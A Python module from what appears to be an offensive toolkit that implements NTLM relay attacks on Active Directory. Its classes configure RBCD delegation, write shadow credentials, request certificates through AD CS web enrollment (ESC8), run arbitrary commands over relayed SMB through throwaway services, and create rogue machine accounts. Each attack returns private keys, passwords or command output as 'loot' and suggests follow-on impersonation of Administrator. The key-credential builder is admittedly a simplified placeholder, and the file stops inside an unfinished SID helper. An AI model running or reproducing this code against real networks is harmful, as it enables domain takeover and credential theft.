"""
winxploit.relay.attacks - Relay Attack Handlers
=================================================

Relay attack implementations for different target protocols.  Each class
handles the post-authentication phase of an NTLM relay, executing a
specific abuse technique against the relay target.

Attack types:

- **LDAPRBCDAttack** -- Creates Resource-Based Constrained Delegation (RBCD)
  entry via ``msDS-AllowedToActOnBehalfOfOtherIdentity``.
- **LDAPShadowCredAttack** -- Writes Shadow Credentials
  (``msDS-KeyCredentialLink``) for PKINIT-based authentication.
- **ADCSRelayAttack** -- Requests certificates via AD CS web enrollment
  (ESC8 attack).
- **SMBExecAttack** -- Executes commands via relayed SMB sessions using
  SCM service creation.
- **LDAPAddComputerAttack** -- Creates a machine account via LDAP using
  the ``ms-DS-MachineAccountQuota``.

Each attack returns a :class:`RelayResult` with success status, details,
and any loot (certificates, hashes, command output).

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import base64
import contextlib
import logging
import os
import random
import string
import struct
import time
from dataclasses import dataclass, field
from typing import Any

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Conditional imports
# ---------------------------------------------------------------------------

try:
    import ldap3
    from ldap3 import MODIFY_REPLACE, MODIFY_ADD

    _HAS_LDAP3 = True
except ImportError:
    _HAS_LDAP3 = False

try:
    from impacket.dcerpc.v5 import scmr
    from impacket.dcerpc.v5 import transport as dcerpc_transport
    from impacket.smbconnection import SMBConnection

    _HAS_IMPACKET = True
except ImportError:
    _HAS_IMPACKET = False

try:
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.x509.oid import NameOID

    _HAS_CRYPTOGRAPHY = True
except ImportError:
    _HAS_CRYPTOGRAPHY = False


# ---------------------------------------------------------------------------
# RelayResult
# ---------------------------------------------------------------------------


@dataclass(slots=True)
class RelayResult:
    """Result of a relay attack execution.

    Attributes:
        success:   Whether the attack succeeded.
        details:   Human-readable description of what happened.
        loot:      Machine-readable data extracted (certs, hashes, output).
        attack_type: Name of the attack that was executed.
        target:    Target URI that was attacked.
        timestamp: When the attack was executed.
    """

    success: bool
    details: str = ""
    loot: dict[str, Any] = field(default_factory=dict)
    attack_type: str = ""
    target: str = ""
    timestamp: float = field(default_factory=time.time)

    def to_dict(self) -> dict[str, Any]:
        """Return a JSON-safe dictionary representation."""
        return {
            "success": self.success,
            "details": self.details,
            "loot": self.loot,
            "attack_type": self.attack_type,
            "target": self.target,
            "timestamp": self.timestamp,
        }


# ---------------------------------------------------------------------------
# LDAP RBCD Attack
# ---------------------------------------------------------------------------


class LDAPRBCDAttack:
    """Relay attack: creates RBCD delegation via LDAP.

    Writes the ``msDS-AllowedToActOnBehalfOfOtherIdentity`` attribute on
    a target computer object, allowing a controlled machine account to
    impersonate any user to that target via S4U2Proxy.

    After successful RBCD delegation:
    1. Use ``getST.py`` with ``-impersonate Administrator`` to obtain a
       service ticket.
    2. Pass-the-ticket to the target for privileged access.

    Attributes:
        machine_account_sid:  SID of the machine account to delegate to.
        machine_account:      Name of the machine account (e.g. ``FAKE01$``).
        target_computer_dn:   Distinguished name of the target computer.
    """

    def __init__(
        self,
        machine_account: str = "",
        machine_account_sid: str = "",
        target_computer_dn: str = "",
        domain: str = "",
    ) -> None:
        self.machine_account: str = machine_account
        self.machine_account_sid: str = machine_account_sid
        self.target_computer_dn: str = target_computer_dn
        self.domain: str = domain

    def execute(self, client: Any, target_info: dict[str, Any]) -> RelayResult:
        """Create RBCD delegation entry on the target computer.

        Args:
            client:      Authenticated LDAP connection (relayed session).
            target_info: Dict with keys ``target_dn``, ``target_host``,
                         and optionally ``domain_dn``.

        Returns:
            :class:`RelayResult` indicating success or failure.
        """
        target_dn = target_info.get("target_dn", self.target_computer_dn)
        target_host = target_info.get("target_host", "")

        if not target_dn:
            return RelayResult(
                success=False,
                details="No target computer DN provided for RBCD attack",
                attack_type="ldap_rbcd",
                target=target_host,
            )

        if not self.machine_account_sid:
            return RelayResult(
                success=False,
                details="No machine account SID provided for RBCD delegation",
                attack_type="ldap_rbcd",
                target=target_host,
            )

        try:
            # Build the security descriptor for RBCD
            # This is a binary SD containing the machine account SID
            sd_bytes = self._build_rbcd_security_descriptor(self.machine_account_sid)

            # Modify the target computer's msDS-AllowedToActOnBehalfOfOtherIdentity
            if _HAS_LDAP3 and isinstance(client, ldap3.Connection):
                success = client.modify(
                    target_dn,
                    {
                        "msDS-AllowedToActOnBehalfOfOtherIdentity": [
                            (MODIFY_REPLACE, [sd_bytes])
                        ]
                    },
                )

                if success:
                    return RelayResult(
                        success=True,
                        details=(
                            f"RBCD delegation configured: {self.machine_account} "
                            f"can now impersonate users to {target_dn}"
                        ),
                        loot={
                            "machine_account": self.machine_account,
                            "machine_account_sid": self.machine_account_sid,
                            "target_dn": target_dn,
                            "next_step": (
                                f"getST.py -spn cifs/{target_host} "
                                f"-impersonate Administrator "
                                f"{self.domain}/{self.machine_account}"
                            ),
                        },
                        attack_type="ldap_rbcd",
                        target=target_host,
                    )
                else:
                    error_msg = str(client.result) if hasattr(client, "result") else "unknown error"
                    return RelayResult(
                        success=False,
                        details=f"LDAP modify failed: {error_msg}",
                        attack_type="ldap_rbcd",
                        target=target_host,
                    )
            else:
                # Fallback: use raw LDAP modify via Impacket client
                return self._execute_impacket_ldap(client, target_dn, sd_bytes, target_host)

        except Exception as exc:
            logger.error("RBCD attack failed: %s", exc)
            return RelayResult(
                success=False,
                details=f"RBCD attack failed: {exc}",
                attack_type="ldap_rbcd",
                target=target_host,
            )

    def _execute_impacket_ldap(
        self,
        client: Any,
        target_dn: str,
        sd_bytes: bytes,
        target_host: str,
    ) -> RelayResult:
        """Attempt RBCD modification via Impacket LDAP client.

        Falls back to direct Impacket LDAP operations when ldap3 is not
        the client type.
        """
        try:
            # Impacket's LDAP client has a modify() method
            if hasattr(client, "modify"):
                client.modify(
                    target_dn,
                    {"msDS-AllowedToActOnBehalfOfOtherIdentity": [(2, [sd_bytes])]},
                )
                return RelayResult(
                    success=True,
                    details=(
                        f"RBCD delegation configured via Impacket LDAP: "
                        f"{self.machine_account} -> {target_dn}"
                    ),
                    loot={
                        "machine_account": self.machine_account,
                        "machine_account_sid": self.machine_account_sid,
                        "target_dn": target_dn,
                    },
                    attack_type="ldap_rbcd",
                    target=target_host,
                )
        except Exception as exc:
            pass

        return RelayResult(
            success=False,
            details="RBCD attack: unsupported LDAP client type",
            attack_type="ldap_rbcd",
            target=target_host,
        )

    @staticmethod
    def _build_rbcd_security_descriptor(sid_string: str) -> bytes:
        """Build a binary security descriptor for RBCD delegation.

        Constructs a minimal ACL with an ACE granting the specified SID
        the ability to delegate.

        Args:
            sid_string: SID string (e.g. ``S-1-5-21-...``).

        Returns:
            Raw bytes of the security descriptor.
        """
        # Parse the SID string into binary form
        sid_bytes = _sid_string_to_bytes(sid_string)

        # Build a minimal DACL with a single ACCESS_ALLOWED_ACE
        # ACE: Type=0x00 (ACCESS_ALLOWED), Flags=0x00, Mask=0x000F003F (GENERIC_ALL)
        ace_type = 0x00
        ace_flags = 0x00
        ace_mask = 0x000F003F  # GENERIC_ALL
        ace_body = struct.pack("<I", ace_mask) + sid_bytes
        ace_size = 4 + len(ace_body)  # header (4 bytes) + body
        ace = struct.pack("<BBH", ace_type, ace_flags, ace_size) + ace_body

        # ACL header: Revision=0x02, Sbz1=0x00, AclSize, AceCount=1, Sbz2=0x0000
        acl_size = 8 + len(ace)
        acl = struct.pack("<BBHHH", 0x02, 0x00, acl_size, 1, 0x0000) + ace

        # Security Descriptor: Revision=1, Sbz1=0, Control=0x0004 (SE_DACL_PRESENT)
        # OffsetOwner=0, OffsetGroup=0, OffsetSacl=0, OffsetDacl=20
        sd_header = struct.pack("<BBHIIIII", 0x01, 0x00, 0x0004, 0, 0, 0, 20)
        return sd_header + acl


# ---------------------------------------------------------------------------
# LDAP Shadow Credentials Attack
# ---------------------------------------------------------------------------


class LDAPShadowCredAttack:
    """Relay attack: writes Shadow Credentials (msDS-KeyCredentialLink).

    Generates an X.509 key pair, constructs a KEY_CREDENTIAL structure,
    and writes it to the target object's ``msDS-KeyCredentialLink``
    attribute.  The generated certificate can then be used with PKINIT
    for Kerberos authentication and NTLM hash recovery via U2U.

    Requires the ``cryptography`` library for key generation.
    """

    def __init__(
        self,
        target_dn: str = "",
        target_sam: str = "",
        domain: str = "",
    ) -> None:
        self.target_dn: str = target_dn
        self.target_sam: str = target_sam
        self.domain: str = domain

    def execute(self, client: Any, target_info: dict[str, Any]) -> RelayResult:
        """Write shadow credentials to the target object.

        Args:
            client:      Authenticated LDAP connection (relayed session).
            target_info: Dict with ``target_dn``, ``target_sam``, ``domain``.

        Returns:
            :class:`RelayResult` with PFX data in loot on success.
        """
        target_dn = target_info.get("target_dn", self.target_dn)
        target_sam = target_info.get("target_sam", self.target_sam)
        target_host = target_info.get("target_host", "")
        domain = target_info.get("domain", self.domain)

        if not target_dn:
            return RelayResult(
                success=False,
                details="No target DN provided for shadow credentials attack",
                attack_type="ldap_shadow_cred",
                target=target_host,
            )

        if not _HAS_CRYPTOGRAPHY:
            return RelayResult(
                success=False,
                details=(
                    "The 'cryptography' library is required for shadow "
                    "credentials.  Install with: pip install cryptography"
                ),
                attack_type="ldap_shadow_cred",
                target=target_host,
            )

        try:
            # Generate RSA key pair
            private_key = rsa.generate_private_key(
                public_exponent=65537,
                key_size=2048,
            )
            public_key = private_key.public_key()

            # Serialize public key in DER format for the KeyCredentialLink
            public_key_der = public_key.public_bytes(
                encoding=serialization.Encoding.DER,
                format=serialization.PublicFormat.SubjectPublicKeyInfo,
            )

            # Build the KEY_CREDENTIAL_LINK value
            # This is a simplified version; the full structure includes
            # Version, KeyID, KeyHash, KeyMaterial, KeyUsage, KeySource,
            # DeviceId, CustomKeyInformation, and timestamps
            device_id = os.urandom(16)  # Random device GUID
            key_id = os.urandom(32)  # SHA256 of the public key (simplified)

            # Build a B64-encoded key credential value
            # In production, this uses the full DNWithBinary format
            key_credential_value = self._build_key_credential(
                public_key_der, key_id, device_id,
            )

            # Write to LDAP
            if _HAS_LDAP3 and isinstance(client, ldap3.Connection):
                success = client.modify(
                    target_dn,
                    {
                        "msDS-KeyCredentialLink": [
                            (MODIFY_ADD, [key_credential_value])
                        ]
                    },
                )
            else:
                # Fallback for Impacket LDAP client
                success = False
                if hasattr(client, "modify"):
                    with contextlib.suppress(Exception):
                        client.modify(
                            target_dn,
                            {"msDS-KeyCredentialLink": [(0, [key_credential_value])]},
                        )
                        success = True

            if success:
                # Export private key as PEM
                private_pem = private_key.private_bytes(
                    encoding=serialization.Encoding.PEM,
                    format=serialization.PrivateFormat.PKCS8,
                    encryption_algorithm=serialization.NoEncryption(),
                ).decode("ascii")

                return RelayResult(
                    success=True,
                    details=(
                        f"Shadow credentials written to {target_dn}.  "
                        f"Use the generated PFX/PEM with PKINIT to authenticate "
                        f"as {target_sam or target_dn} and request the NT hash "
                        f"via U2U TGS-REQ."
                    ),
                    loot={
                        "target_dn": target_dn,
                        "target_sam": target_sam,
                        "private_key_pem": private_pem,
                        "device_id": device_id.hex(),
                        "key_id": key_id.hex(),
                        "next_step": (
                            f"gettgtpkinit.py -cert-pem <cert> -key-pem <key> "
                            f"{domain}/{target_sam}"
                        ),
                    },
                    attack_type="ldap_shadow_cred",
                    target=target_host,
                )

            error_msg = ""
            if _HAS_LDAP3 and isinstance(client, ldap3.Connection):
                error_msg = str(client.result) if hasattr(client, "result") else "unknown"
            return RelayResult(
                success=False,
                details=f"Failed to write shadow credentials: {error_msg}",
                attack_type="ldap_shadow_cred",
                target=target_host,
            )

        except Exception as exc:
            logger.error("Shadow credentials attack failed: %s", exc)
            return RelayResult(
                success=False,
                details=f"Shadow credentials attack failed: {exc}",
                attack_type="ldap_shadow_cred",
                target=target_host,
            )

    @staticmethod
    def _build_key_credential(
        public_key_der: bytes,
        key_id: bytes,
        device_id: bytes,
    ) -> str:
        """Build a KEY_CREDENTIAL structure for msDS-KeyCredentialLink.

        This constructs a simplified key credential value.  The actual
        Windows format uses a DNWithBinary structure containing a
        serialized KEY_CREDENTIAL blob.

        Args:
            public_key_der: DER-encoded public key bytes.
            key_id:         32-byte key identifier.
            device_id:      16-byte device GUID.

        Returns:
            Base64-encoded key credential string.
        """
        # Version 2 KEY_CREDENTIAL structure (simplified)
        # Real implementation would use proper DPAPI structures
        version = struct.pack("<I", 0x00000200)  # Version 2
        key_usage = struct.pack("<B", 0x01)  # NGC (Next Generation Credentials)
        key_source = struct.pack("<B", 0x00)  # AD

        # Entries: each is TLV (Type 2 bytes, Length 4 bytes, Value)
        entries = bytearray()

        # Entry 1: KeyID (type=0x0001)
        entries += struct.pack("<HI", 0x0001, len(key_id))
        entries += key_id

        # Entry 2: KeyHash (type=0x0002) - use key_id as placeholder
        entries += struct.pack("<HI", 0x0002, len(key_id))
        entries += key_id

        # Entry 3: KeyMaterial (type=0x0003) - public key
        entries += struct.pack("<HI", 0x0003, len(public_key_der))
        entries += public_key_der

        # Entry 4: KeyUsage (type=0x0004)
        entries += struct.pack("<HI", 0x0004, 1)
        entries += key_usage

        # Entry 5: KeySource (type=0x0005)
        entries += struct.pack("<HI", 0x0005, 1)
        entries += key_source

        # Entry 6: DeviceId (type=0x0006)
        entries += struct.pack("<HI", 0x0006, len(device_id))
        entries += device_id

        # Final blob: Version + entries
        blob = version + bytes(entries)

        return base64.b64encode(blob).decode("ascii")


# ---------------------------------------------------------------------------
# ADCS Relay Attack (ESC8)
# ---------------------------------------------------------------------------


class ADCSRelayAttack:
    """Relay attack: request certificate via AD CS web enrollment (ESC8).

    Relays the captured NTLM authentication to an AD CS web enrollment
    endpoint (``/certsrv/certfnsh.asp``) to request a certificate on
    behalf of the coerced account.

    The obtained certificate can be used for PKINIT authentication or
    Schannel TLS client auth, enabling full domain compromise when a
    domain controller account is coerced.

    Attributes:
        template:  Certificate template to request (e.g. ``"User"``,
                   ``"Machine"``, ``"DomainController"``).
        ca_name:   Name of the Certificate Authority.
        adcs_host: Hostname of the ADCS server.
    """

    def __init__(
        self,
        template: str = "User",
        ca_name: str = "",
        adcs_host: str = "",
    ) -> None:
        self.template: str = template
        self.ca_name: str = ca_name
        self.adcs_host: str = adcs_host

    def execute(self, client: Any, target_info: dict[str, Any]) -> RelayResult:
        """Request a certificate via relayed HTTP session to AD CS.

        Args:
            client:      Authenticated HTTP session (relayed).
            target_info: Dict with ``adcs_host``, ``ca_name``, ``template``,
                         ``target_account``.

        Returns:
            :class:`RelayResult` with PEM certificate in loot on success.
        """
        adcs_host = target_info.get("adcs_host", self.adcs_host)
        ca_name = target_info.get("ca_name", self.ca_name)
        template = target_info.get("template", self.template)
        target_account = target_info.get("target_account", "")

        if not adcs_host:
            return RelayResult(
                success=False,
                details="No ADCS host provided for ESC8 attack",
                attack_type="adcs_esc8",
                target=adcs_host,
            )

        try:
            # Build certificate signing request (CSR)
            if not _HAS_CRYPTOGRAPHY:
                return RelayResult(
                    success=False,
                    details=(
                        "The 'cryptography' library is required for ADCS "
                        "attacks.  Install with: pip install cryptography"
                    ),
                    attack_type="adcs_esc8",
                    target=adcs_host,
                )

            private_key = rsa.generate_private_key(
                public_exponent=65537,
                key_size=2048,
            )

            # Build CSR
            csr = (
                x509.CertificateSigningRequestBuilder()
                .subject_name(
                    x509.Name([
                        x509.NameAttribute(NameOID.COMMON_NAME, target_account or "winxploit"),
                    ])
                )
                .sign(private_key, hashes.SHA256())
            )

            csr_pem = csr.public_bytes(serialization.Encoding.PEM).decode("ascii")
            csr_der = csr.public_bytes(serialization.Encoding.DER)

            # Format the CSR for the ADCS web enrollment form
            csr_b64 = base64.b64encode(csr_der).decode("ascii")

            # Submit the CSR to the ADCS web enrollment endpoint
            # /certsrv/certfnsh.asp expects a POST with:
            #   Mode=newreq
            #   CertRequest=<base64-encoded-CSR>
            #   CertAttrib=CertificateTemplate:<template>
            #   TargetStoreFlags=0
            #   SaveCert=yes

            enrollment_url = f"https://{adcs_host}/certsrv/certfnsh.asp"
            post_data = {
                "Mode": "newreq",
                "CertRequest": csr_b64,
                "CertAttrib": f"CertificateTemplate:{template}",
                "TargetStoreFlags": "0",
                "SaveCert": "yes",
            }

            # Execute the enrollment request via the relayed HTTP client
            response = self._submit_enrollment(client, enrollment_url, post_data)

            if response is None:
                return RelayResult(
                    success=False,
                    details=(
                        f"ADCS enrollment request to {enrollment_url} failed.  "
                        f"The relayed session may not have sufficient permissions "
                        f"to enroll in template '{template}'."
                    ),
                    attack_type="adcs_esc8",
                    target=adcs_host,
                )

            # Extract the certificate from the response
            cert_pem = self._extract_certificate(response)

            if cert_pem:
                private_pem = private_key.private_bytes(
                    encoding=serialization.Encoding.PEM,
                    format=serialization.PrivateFormat.PKCS8,
                    encryption_algorithm=serialization.NoEncryption(),
                ).decode("ascii")

                return RelayResult(
                    success=True,
                    details=(
                        f"Certificate obtained from {adcs_host} using "
                        f"template '{template}' for account '{target_account}'"
                    ),
                    loot={
                        "certificate_pem": cert_pem,
                        "private_key_pem": private_pem,
                        "ca_name": ca_name,
                        "template": template,
                        "target_account": target_account,
                        "adcs_host": adcs_host,
                        "next_step": (
                            f"gettgtpkinit.py -cert-pem <cert> -key-pem <key> "
                            f"<domain>/{target_account}"
                        ),
                    },
                    attack_type="adcs_esc8",
                    target=adcs_host,
                )

            return RelayResult(
                success=False,
                details=(
                    f"ADCS enrollment response received but no certificate "
                    f"was extracted.  Template '{template}' may require "
                    f"CA manager approval."
                ),
                attack_type="adcs_esc8",
                target=adcs_host,
            )

        except Exception as exc:
            logger.error("ADCS relay attack failed: %s", exc)
            return RelayResult(
                success=False,
                details=f"ADCS relay attack failed: {exc}",
                attack_type="adcs_esc8",
                target=adcs_host,
            )

    def _submit_enrollment(
        self,
        client: Any,
        url: str,
        data: dict[str, str],
    ) -> str | None:
        """Submit a certificate enrollment request via the relayed client.

        Args:
            client: The relayed HTTP session object.
            url:    ADCS enrollment URL.
            data:   POST form data.

        Returns:
            Response body as string, or ``None`` on failure.
        """
        try:
            # Try requests-style client
            if hasattr(client, "post"):
                response = client.post(url, data=data, verify=False)
                if hasattr(response, "status_code") and response.status_code == 200:
                    return response.text if hasattr(response, "text") else str(response)
                return None

            # Try urllib-style client
            if hasattr(client, "request"):
                import urllib.parse
                encoded_data = urllib.parse.urlencode(data).encode("utf-8")
                response = client.request("POST", url, body=encoded_data)
                if hasattr(response, "read"):
                    return response.read().decode("utf-8", errors="replace")
                return None

            logger.warning("Unknown HTTP client type for ADCS enrollment: %s", type(client))
            return None

        except Exception as exc:
            logger.error("ADCS enrollment submission failed: %s", exc)
            return None

    @staticmethod
    def _extract_certificate(response_body: str) -> str | None:
        """Extract a PEM certificate from the ADCS response HTML.

        The response from ``certfnsh.asp`` contains the certificate in
        various formats.  We look for the Base64-encoded DER certificate.

        Args:
            response_body: HTML response from the enrollment endpoint.

        Returns:
            PEM certificate string, or ``None`` if not found.
        """
        import re

        # Look for the certificate download link or embedded cert
        # Pattern 1: Base64 encoded certificate in response
        cert_pattern = re.compile(
            r"-----BEGIN CERTIFICATE-----\s*(.+?)\s*-----END CERTIFICATE-----",
            re.DOTALL,
        )
        match = cert_pattern.search(response_body)
        if match:
            return f"-----BEGIN CERTIFICATE-----\n{match.group(1).strip()}\n-----END CERTIFICATE-----"

        # Pattern 2: certnew.cer download link with request ID
        req_id_pattern = re.compile(r"certnew\.cer\?ReqID=(\d+)")
        match = req_id_pattern.search(response_body)
        if match:
            # Certificate was issued but needs to be downloaded separately
            logger.info("Certificate issued with ReqID=%s, download required", match.group(1))
            return None

        # Pattern 3: Base64 blob without PEM headers
        b64_pattern = re.compile(
            r'value="([A-Za-z0-9+/=\r\n]{100,})"',
        )
        match = b64_pattern.search(response_body)
        if match:
            b64_cert = match.group(1).replace("\r", "").replace("\n", "")
            return (
                f"-----BEGIN CERTIFICATE-----\n"
                f"{b64_cert}\n"
                f"-----END CERTIFICATE-----"
            )

        return None


# ---------------------------------------------------------------------------
# SMB Exec Attack
# ---------------------------------------------------------------------------


class SMBExecAttack:
    """Relay attack: execute commands via relayed SMB session.

    Uses the Service Control Manager (SCM) service creation technique
    (same as smbexec) to execute arbitrary commands on the target via
    the relayed SMB session.

    Attributes:
        command:  Command to execute on the target.
    """

    def __init__(self, command: str = "") -> None:
        self.command: str = command

    def execute(self, client: Any, target_info: dict[str, Any]) -> RelayResult:
        """Execute a command via the relayed SMB session.

        Args:
            client:      Authenticated SMB connection (relayed session).
            target_info: Dict with ``target_host``, ``command`` (override).

        Returns:
            :class:`RelayResult` with command output in loot.
        """
        target_host = target_info.get("target_host", "")
        command = target_info.get("command", self.command)

        if not command:
            return RelayResult(
                success=False,
                details="No command specified for SMB exec attack",
                attack_type="smb_exec",
                target=target_host,
            )

        if not _HAS_IMPACKET:
            return RelayResult(
                success=False,
                details=(
                    "The Impacket library is required for SMB exec.  "
                    "Install with: pip install impacket"
                ),
                attack_type="smb_exec",
                target=target_host,
            )

        try:
            output = self._smbexec(client, command, target_host)

            return RelayResult(
                success=True,
                details=f"Command executed on {target_host}: {command}",
                loot={
                    "command": command,
                    "output": output,
                    "target_host": target_host,
                },
                attack_type="smb_exec",
                target=target_host,
            )

        except Exception as exc:
            logger.error("SMB exec attack failed: %s", exc)
            return RelayResult(
                success=False,
                details=f"SMB exec attack failed: {exc}",
                attack_type="smb_exec",
                target=target_host,
            )

    def _smbexec(self, smb_client: Any, command: str, target_host: str) -> str:
        """Execute a command via SCM service creation.

        Creates a temporary Windows service whose binary path is
        ``cmd.exe /c <command>``, starts it, reads the output, and
        cleans up.

        Args:
            smb_client:   Impacket SMBConnection (relayed session).
            command:      Command to execute.
            target_host:  Target hostname for RPC transport string.

        Returns:
            Command output as string.
        """
        # Generate random names for service and output file
        service_name = "".join(random.choices(string.ascii_uppercase + string.digits, k=8))
        output_filename = "".join(random.choices(string.ascii_uppercase + string.digits, k=8)) + ".tmp"

        # Connect to SCM via DCE/RPC
        string_binding = rf"ncacn_np:{target_host}[\pipe\svcctl]"
        rpc_transport_obj = dcerpc_transport.DCERPCTransportFactory(string_binding)

        if isinstance(smb_client, SMBConnection):
            rpc_transport_obj.set_smb_connection(smb_client)
        else:
            # If client is not a direct SMBConnection, try to use it anyway
            rpc_transport_obj.set_smb_connection(smb_client)

        dce = rpc_transport_obj.get_dce_rpc()
        dce.connect()
        dce.bind(scmr.MSRPC_UUID_SCMR)

        resp = scmr.hROpenSCManagerW(dce)
        sc_handle = resp["lpScHandle"]

        # Build service binary path
        bin_path = (
            f"%COMSPEC% /Q /c {command} > "
            f"%SystemRoot%\\Temp\\{output_filename} 2>&1"
        )

        try:
            # Create and start the service
            resp = scmr.hRCreateServiceW(
                dce, sc_handle, service_name, service_name,
                lpBinaryPathName=bin_path,
                dwStartType=scmr.SERVICE_DEMAND_START,
            )
            svc_handle = resp["lpServiceHandle"]

            try:
                scmr.hRStartServiceW(dce, svc_handle)
            except Exception:
                # Service exits immediately (not a real service)
                pass

            # Clean up the service
            with contextlib.suppress(Exception):
                scmr.hRDeleteService(dce, svc_handle)
            with contextlib.suppress(Exception):
                scmr.hRCloseServiceHandle(dce, svc_handle)

            # Read output file
            time.sleep(1)  # Brief wait for output file to be written
            output = self._read_output(smb_client, output_filename)

            return output

        except Exception:
            # Attempt cleanup
            with contextlib.suppress(Exception):
                resp2 = scmr.hROpenServiceW(dce, sc_handle, service_name)
                scmr.hRDeleteService(dce, resp2["lpServiceHandle"])
                scmr.hRCloseServiceHandle(dce, resp2["lpServiceHandle"])
            raise
        finally:
            with contextlib.suppress(Exception):
                scmr.hRCloseServiceHandle(dce, sc_handle)
            with contextlib.suppress(Exception):
                dce.disconnect()

    @staticmethod
    def _read_output(smb_client: Any, filename: str) -> str:
        """Read command output from the target's temp directory.

        Args:
            smb_client: SMBConnection to the target.
            filename:   Output file name in ``C:\\Windows\\Temp\\``.

        Returns:
            Command output as string.
        """
        share = "C$"
        path = f"\\Windows\\Temp\\{filename}"

        buf = bytearray()

        def _store(data: bytes) -> None:
            buf.extend(data)

        for attempt in range(5):
            try:
                smb_client.getFile(share, path, _store)
                break
            except Exception:
                if attempt < 4:
                    time.sleep(0.5)
                else:
                    return ""

        # Delete the output file
        with contextlib.suppress(Exception):
            smb_client.deleteFile(share, path)

        return bytes(buf).decode("utf-8", errors="replace").strip()


# ---------------------------------------------------------------------------
# LDAP Add Computer Attack
# ---------------------------------------------------------------------------


class LDAPAddComputerAttack:
    """Relay attack: add a machine account via LDAP.

    Creates a new computer object in Active Directory using the relayed
    LDAP session.  Relies on the ``ms-DS-MachineAccountQuota`` setting
    (default: 10) allowing domain users to add machine accounts.

    The created machine account can then be used for RBCD delegation,
    Silver Ticket attacks, or as a pivot for further attacks.

    Attributes:
        computer_name:     Name for the new computer (e.g. ``FAKE01$``).
        computer_password: Password for the new computer account.
        domain_dn:         Domain distinguished name (e.g. ``DC=corp,DC=local``).
    """

    def __init__(
        self,
        computer_name: str = "",
        computer_password: str = "",
        domain_dn: str = "",
    ) -> None:
        self.computer_name: str = computer_name or self._random_computer_name()
        self.computer_password: str = computer_password or self._random_password()
        self.domain_dn: str = domain_dn

    def execute(self, client: Any, target_info: dict[str, Any]) -> RelayResult:
        """Add a machine account via the relayed LDAP session.

        Args:
            client:      Authenticated LDAP connection (relayed session).
            target_info: Dict with ``domain_dn``, ``computer_name``,
                         ``computer_password``.

        Returns:
            :class:`RelayResult` with computer credentials in loot.
        """
        domain_dn = target_info.get("domain_dn", self.domain_dn)
        computer_name = target_info.get("computer_name", self.computer_name)
        computer_password = target_info.get("computer_password", self.computer_password)
        target_host = target_info.get("target_host", "")

        if not domain_dn:
            return RelayResult(
                success=False,
                details="No domain DN provided for add-computer attack",
                attack_type="ldap_add_computer",
                target=target_host,
            )

        # Ensure the computer name ends with $
        if not computer_name.endswith("$"):
            computer_name += "$"

        computer_hostname = computer_name.rstrip("$")
        computers_dn = f"CN=Computers,{domain_dn}"
        computer_dn = f"CN={computer_hostname},{computers_dn}"

        try:
            # Build the computer object attributes
            # userAccountControl: 0x1000 = WORKSTATION_TRUST_ACCOUNT
            sam_account_name = computer_name
            dns_hostname = f"{computer_hostname}.{self._dn_to_domain(domain_dn)}"

            spns = [
                f"HOST/{computer_hostname}",
                f"HOST/{dns_hostname}",
                f"RestrictedKrbHost/{computer_hostname}",
                f"RestrictedKrbHost/{dns_hostname}",
            ]

            attributes = {
                "objectClass": ["top", "person", "organizationalPerson", "user", "computer"],
                "cn": computer_hostname,
                "sAMAccountName": sam_account_name,
                "userAccountControl": "4096",  # WORKSTATION_TRUST_ACCOUNT
                "dNSHostName": dns_hostname,
                "servicePrincipalName": spns,
                "unicodePwd": self._encode_password(computer_password),
            }

            if _HAS_LDAP3 and isinstance(client, ldap3.Connection):
                success = client.add(computer_dn, attributes=attributes)

                if success:
                    return RelayResult(
                        success=True,
                        details=(
                            f"Machine account '{computer_name}' created in "
                            f"{computers_dn}"
                        ),
                        loot={
                            "computer_name": computer_name,
                            "computer_password": computer_password,
                            "computer_dn": computer_dn,
                            "dns_hostname": dns_hostname,
                            "spns": spns,
                            "next_step": (
                                f"Use '{computer_name}' with password "
                                f"'{computer_password}' for RBCD or Silver Ticket"
                            ),
                        },
                        attack_type="ldap_add_computer",
                        target=target_host,
                    )

                error_msg = str(client.result) if hasattr(client, "result") else "unknown"

                # Check for quota exceeded
                if "constraint" in error_msg.lower() or "quota" in error_msg.lower():
                    return RelayResult(
                        success=False,
                        details=(
                            f"Machine account creation failed: ms-DS-MachineAccountQuota "
                            f"exceeded or insufficient permissions.  Detail: {error_msg}"
                        ),
                        attack_type="ldap_add_computer",
                        target=target_host,
                    )

                return RelayResult(
                    success=False,
                    details=f"LDAP add failed: {error_msg}",
                    attack_type="ldap_add_computer",
                    target=target_host,
                )

            # Fallback for non-ldap3 clients
            return RelayResult(
                success=False,
                details="Unsupported LDAP client type for add-computer",
                attack_type="ldap_add_computer",
                target=target_host,
            )

        except Exception as exc:
            logger.error("Add computer attack failed: %s", exc)
            return RelayResult(
                success=False,
                details=f"Add computer attack failed: {exc}",
                attack_type="ldap_add_computer",
                target=target_host,
            )

    @staticmethod
    def _random_computer_name() -> str:
        """Generate a random computer name."""
        suffix = "".join(random.choices(string.ascii_uppercase + string.digits, k=6))
        return f"WXPL{suffix}$"

    @staticmethod
    def _random_password(length: int = 24) -> str:
        """Generate a random password for the machine account."""
        chars = string.ascii_letters + string.digits + "!@#$%^&*()"
        return "".join(random.choices(chars, k=length))

    @staticmethod
    def _encode_password(password: str) -> bytes:
        """Encode password for LDAP unicodePwd attribute.

        AD requires the password to be surrounded by double quotes and
        encoded as UTF-16-LE.

        Args:
            password: The plaintext password.

        Returns:
            UTF-16-LE encoded password wrapped in quotes.
        """
        return f'"{password}"'.encode("utf-16-le")

    @staticmethod
    def _dn_to_domain(dn: str) -> str:
        """Convert a DN like ``DC=corp,DC=local`` to ``corp.local``."""
        components = []
        for part in dn.split(","):
            part = part.strip()
            if part.upper().startswith("DC="):
                components.append(part[3:])
        return ".".join(components)


# ---------------------------------------------------------------------------
# Helper: SID string to bytes
# ---------------------------------------------------------------------------


def _sid_string_to_bytes(sid_string: str) -> bytes:
    """Convert a SID string (e.g. ``S-1-5-21-...``) to binary format.

    SID binary format:
    - Revision (1 byte): always 1
    - SubAuthorityCount (1 byte)
    - IdentifierAuthority (6 bytes, big-endian)
    - SubAuthority[n] (4 bytes each, little-endian)

    Args:
        sid_string: SID in standard string format.

    Returns:
        Raw SID bytes.

    Raises:
        ValueError: If the SID string is malformed.
    """
    parts = sid_string.split("-")
    if len(parts) < 4 or parts[0] != "S":
        raise ValueError(f"Invalid SID string: {sid_string}")

